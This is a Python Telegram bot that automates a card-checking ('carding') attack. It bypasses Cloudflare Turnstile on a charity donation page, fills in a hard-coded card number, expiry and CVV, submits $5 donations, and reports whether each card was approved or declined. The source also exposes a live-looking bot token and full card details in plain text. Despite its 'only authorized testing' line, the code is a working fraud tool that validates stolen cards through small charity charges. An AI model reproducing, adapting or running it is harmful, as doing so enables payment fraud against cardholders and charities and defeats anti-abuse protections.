import asyncio
import os
import time
from patchright.async_api import async_playwright
from playwright_captcha import CaptchaType, ClickSolver, FrameworkType
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ═══════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════

BOT_TOKEN = '7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80'
ADMIN_ID = 6843321125

DONATE_URL = "https://donate.givedirect.org/?cid=16058"
CARD_NUMBER = "5104040287872188"
CARD_EXPIRY = "12/27"
CARD_CVV = "951"

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro65@gmail.com",
    "address": "W245",
    "city": "California",
    "zip": "90011",
    "phone": "(201) 364-4558",
}

# ═══════════════════════════════════════════════════════════════════
# TELEGRAM HELPER
# ═══════════════════════════════════════════════════════════════════

async def send_error_to_admin(bot, error_text, screenshot_path=None):
    """يبعت الخطأ والاسكرين شوت للأدمن."""
    try:
        await bot.send_message(
            chat_id=ADMIN_ID,
            text=f"❌ <b>Error Occurred</b>\n\n<code>{error_text[:1000]}</code>",
            parse_mode='HTML'
        )
        if screenshot_path and os.path.exists(screenshot_path):
            with open(screenshot_path, 'rb') as photo:
                await bot.send_photo(
                    chat_id=ADMIN_ID,
                    photo=photo,
                    caption=f"📸 Screenshot of Error"
                )
            os.remove(screenshot_path)
    except Exception as e:
        print(f"Failed to send error to admin: {e}")

# ═══════════════════════════════════════════════════════════════════
# MAIN LOGIC
# ═══════════════════════════════════════════════════════════════════

async def process_payment(bot, chat_id):
    """العملية الكاملة: فتح الصفحة، حل Cloudflare، ملء الفورم، الدفع، قراءة الرد."""
    async with async_playwright() as p:
        browser = None
        page = None
        try:
            # تشغيل المتصفح
            browser = await p.chromium.launch(headless=True)
            context = await browser.new_context(
                user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                viewport={"width": 412, "height": 915},
                locale="en-US",
            )
            page = await context.new_page()

            # 1. فتح الصفحة وحل Cloudflare
            await bot.send_message(chat_id, "🌐 Opening donation page...")
            async with ClickSolver(framework=FrameworkType.PATCHRIGHT, page=page) as solver:
                await page.goto(DONATE_URL, wait_until="domcontentloaded", timeout=60000)
                await bot.send_message(chat_id, "🛡️ Solving Cloudflare...")
                try:
                    await solver.solve_captcha(
                        captcha_container=page,
                        captcha_type=CaptchaType.CLOUDFLARE_TURNSTILE
                    )
                    await bot.send_message(chat_id, "✅ Cloudflare solved!")
                except Exception as e:
                    await bot.send_message(chat_id, f"⚠️ Cloudflare failed: {e}")

            # 2. استنى شوية
            await bot.send_message(chat_id, "⏳ Waiting for page to settle...")
            await page.wait_for_timeout(5000)

            # 3. ملء الفورم
            await bot.send_message(chat_id, "📝 Filling form...")
            await page.locator('input[name="amount"]').first.fill("5.00")
            await page.locator('input[name="firstname"]').first.fill(CUSTOMER["first_name"])
            await page.locator('input[name="lastname"]').first.fill(CUSTOMER["last_name"])
            await page.locator('input[name="email"]').first.fill(CUSTOMER["email"])
            await page.locator('input[name="add1"]').first.fill(CUSTOMER["address"])
            await page.locator('input[name="city"]').first.fill(CUSTOMER["city"])
            await page.locator('input[name="zip"]').first.fill(CUSTOMER["zip"])
            await page.locator('input[name="phone"]').first.fill(CUSTOMER["phone"])

            # 4. استنى ظهور PayFields
            await bot.send_message(chat_id, "💳 Waiting for PayFields to load...")
            try:
                await page.wait_for_selector('#number', state='visible', timeout=30000)
                await bot.send_message(chat_id, "✅ PayFields loaded!")
            except Exception as e:
                await page.screenshot(path="payfields_error.png", full_page=True)
                raise Exception(f"PayFields not loaded: {e}")

            # 5. ملء الكارت
            await bot.send_message(chat_id, "💳 Filling card details...")
            await page.locator('#number').first.click()
            await page.keyboard.type(CARD_NUMBER, delay=50)
            
            await page.locator('#expiration').first.click()
            await page.keyboard.type(CARD_EXPIRY.replace("/", ""), delay=50)
            
            await page.locator('#cvv').first.click()
            await page.keyboard.type(CARD_CVV, delay=50)

            await page.wait_for_timeout(2000)

            # 6. الضغط على Donate
            await bot.send_message(chat_id, "🚀 Clicking Donate...")
            await page.locator('button:has-text("Donate"), input[type="submit"], button[type="submit"]').first.click()

            # 7. انتظار الرد
            await bot.send_message(chat_id, "⏳ Waiting for response...")
            await page.wait_for_timeout(15000)

            # 8. قراءة الرد
            page_text = await page.inner_text("body")

            # 9. تصنيف الرد
            if "Insufficient funds" in page_text:
                result = "❌ DECLINED - INSUFFICIENT FUNDS"
            elif "Declined" in page_text:
                result = "❌ DECLINED"
            elif "Approved" in page_text or "Thank you" in page_text:
                result = "✅ APPROVED"
            else:
                result = "⚠️ UNKNOWN - Check screenshot"

            # 10. اسكرين شوت
            screenshot_path = f"result_{int(time.time())}.png"
            await page.screenshot(path=screenshot_path, full_page=True)

            # 11. بعت النتيجة
            await bot.send_message(
                chat_id,
                f"📊 <b>Result:</b> {result}\n\n"
                f"📄 <b>Response:</b>\n<code>{page_text[:1500]}</code>",
                parse_mode='HTML'
            )
            with open(screenshot_path, 'rb') as photo:
                await bot.send_photo(chat_id=chat_id, photo=photo, caption=f"📸 Screenshot")
            os.remove(screenshot_path)

        except Exception as e:
            # بعت الخطأ والاسكرين شوت للأدمن
            error_msg = str(e)
            print(f"❌ Error: {error_msg}")
            
            screenshot_path = None
            if page:
                try:
                    screenshot_path = f"error_{int(time.time())}.png"
                    await page.screenshot(path=screenshot_path, full_page=True)
                except:
                    pass
            
            await send_error_to_admin(bot, error_msg, screenshot_path)
            
            try:
                await bot.send_message(
                    chat_id,
                    f"❌ <b>Operation Failed</b>\n\n<code>{error_msg[:500]}</code>\n\n"
                    f"📸 Screenshot sent to admin.",
                    parse_mode='HTML'
                )
            except:
                pass
        finally:
            if browser:
                await browser.close()

# ═══════════════════════════════════════════════════════════════════
# TELEGRAM HANDLERS
# ═══════════════════════════════════════════════════════════════════

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    await update.message.reply_text(
        f"👋 Welcome {user.first_name}!\n\n"
        f"🚀 Use <code>/gd</code> to run a test payment on GiveDirect.\n"
        f"💰 Amount: $5.00\n"
        f"💳 Card: {CARD_NUMBER[:6]}****\n\n"
        f"⚠️ <b>Note:</b> Only authorized testing allowed.",
        parse_mode='HTML'
    )

async def gd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """أمر /gd لتشغيل العملية."""
    user = update.effective_user
    await update.message.reply_text(
        f"🚀 Starting GiveDirect test for {user.first_name}...\n"
        f"⏱️ This will take about 60 seconds.",
        parse_mode='HTML'
    )
    
    await process_payment(context.bot, update.effective_chat.id)

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """هاندلر للأخطاء العامة."""
    print(f"Update {update} caused error {context.error}")
    if context.error:
        await send_error_to_admin(context.bot, str(context.error))

# ═══════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("gd", gd_command))
    app.add_error_handler(error_handler)
    
    print("🚀 Bot is running...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
